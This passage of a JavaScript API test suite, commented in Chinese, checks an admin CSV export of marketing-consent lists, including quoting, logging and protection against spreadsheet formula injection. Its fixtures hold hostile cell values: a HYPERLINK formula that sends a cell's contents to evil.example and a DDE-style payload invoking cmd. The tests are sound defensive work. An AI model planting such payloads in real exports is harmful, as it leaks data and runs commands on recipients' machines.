  assert.equal((await call(env, 'GET', '/api/me', { cookie: player.cookie })).data.user, null);
});

T('管理匯出：三份 CSV 的人剛好對；公式開頭的儲存格被加上單引號；每次匯出留紀錄', async () => {
  const env = newEnv();
  const tok = await fakeCredential({ sub: '999', email: 'boss@example.com' });
  const people = [
    [{ sub: 'e1', email: 'explicit1@example.com', given_name: '=HYPERLINK("https://evil.example/?"&B2,"點我")' }, true],
    [{ sub: 'e2', email: '+1@evil.example', given_name: '@SUM(1+1)*cmd|\' /C calc\'!A0' }, true],
    [{ sub: 'n1', email: 'notice1@example.com', given_name: '-2+3' }, false],
    [{ sub: 'n2', email: 'notice2@example.com', given_name: '小明, "阿明"' }, false],
    [{ sub: 'o1', email: 'off1@example.com', given_name: 'Off One' }, true],
    [{ sub: 'o2', email: 'off2@example.com', given_name: '\tTab' }, false],
  ];
  const cookies = {};
  for (const [c, tick] of people) cookies[c.sub] = (await signIn(env, c, { marketing: tick })).cookie;
  for (const id of ['o1', 'o2']) await call(env, 'POST', '/api/marketing', { cookie: cookies[id], body: { state: 'off', ver: '3' } });
  await save(env, cookies.e1, 'duvet', { base: 0, data: { total: 1234 }, score: 1234 });
  const get = async (list) => { const r = await call(env, 'GET', '/api/admin/export?list=' + list, { bearer: tok }); assert.equal(r.status, 200); return r; };
  const emails = (text) => ['explicit1@', '+1@evil', 'notice1@', 'notice2@', 'off1@', 'off2@'].filter((e) => text.includes(e));

  const ex = await get('explicit');
  assert.match(ex.headers.get('content-type'), /text\/csv/); assert.match(ex.headers.get('content-disposition'), /attachment; filename="explicit-\d{4}-\d\d-\d\d\.csv"/); assert.equal(ex.headers.get('cache-control'), 'no-store');
  assert.equal(ex.text.charCodeAt(0), 0xfeff);
  assert.deepEqual(emails(ex.text), ['explicit1@', '+1@evil']); assert.equal(ex.text.trim().split('\r\n').length, 3);
  assert.match(ex.text.split('\r\n')[0], /行銷狀態/);
  const co = await get('contact');
  assert.deepEqual(emails(co.text), ['explicit1@', '+1@evil', 'notice1@', 'notice2@']); assert.equal(co.text.trim().split('\r\n').length, 5);
  assert.match(co.text, /\/api\/unsub\?t=[a-f0-9]{32}/);
  const all = await get('all');
  assert.equal(emails(all.text).length, 6); assert.match(all.text, /已拒絕/); assert.match(all.text, /未拒絕/); assert.match(all.text, /明確同意/); assert.match(all.text, /,1234,/);
  // 公式注入：危險開頭的儲存格都以 "' 開頭
  assert.ok(all.text.includes('"\'=HYPERLINK(""https://evil.example/?""&B2,'));   // 名字在登入時已截成 40 個字
  assert.ok(all.text.includes('"\'+1@evil.example"')); assert.ok(all.text.includes('"\'@SUM(1+1)')); assert.ok(all.text.includes('"\'-2+3"')); assert.ok(all.text.includes('"\'\tTab"'));
  assert.ok(all.text.includes('"小明, ""阿明"""'));
  for (const line of [ex.text, co.text, all.text].join('\r\n').split('\r\n')) for (const cell of line.split(/,(?=")/)) assert.doesNotMatch(cell, /^"[=+\-@\t\r]/, 'unescaped: ' + cell);
  assert.equal((await call(env, 'GET', '/api/admin/export?list=nope', { bearer: tok })).status, 400);
  assert.deepEqual(sql(env, "SELECT email, source FROM consent_log WHERE action='export' ORDER BY id").map((r) => r.email + ' ' + r.source), ['boss@example.com explicit:2', 'boss@example.com contact:4', 'boss@example.com all:6']);
  // 名字最長 40 個字
  await signIn(env, { sub: 'long', email: 'long@example.com', given_name: 'x'.repeat(200) });
  assert.equal(one(env, "SELECT name FROM users WHERE id='long'").name.length, 40);
});

let pass = 0; const failed = [];
for (const [name, f] of tests) {
  try { await f(); pass++; console.log('  ok   ' + name); } catch (e) { failed.push(name); console.log('  FAIL ' + name + '\n       ' + String(e && e.stack || e).split('\n').slice(0, 4).join('\n       ')); }
}
console.log('\nAPI: ' + pass + ' / ' + tests.length + ' passed' + (failed.length ? '，失敗：' + failed.join('；') : ''));
process.exit(failed.length ? 1 : 0);
